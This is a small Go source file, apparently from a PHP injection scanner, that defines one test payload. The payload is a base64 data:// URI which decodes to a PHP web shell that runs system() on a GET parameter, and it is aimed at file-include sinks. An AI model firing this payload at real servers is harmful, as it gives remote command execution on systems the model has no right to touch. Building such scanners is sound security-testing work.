package phpinject

var payloads = []Payload{
	{
		Value:       `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==`,
		Sink:        SinkInclude,
		Description: "include('data://text/plain;base64') inline PHP exec",
	},
}
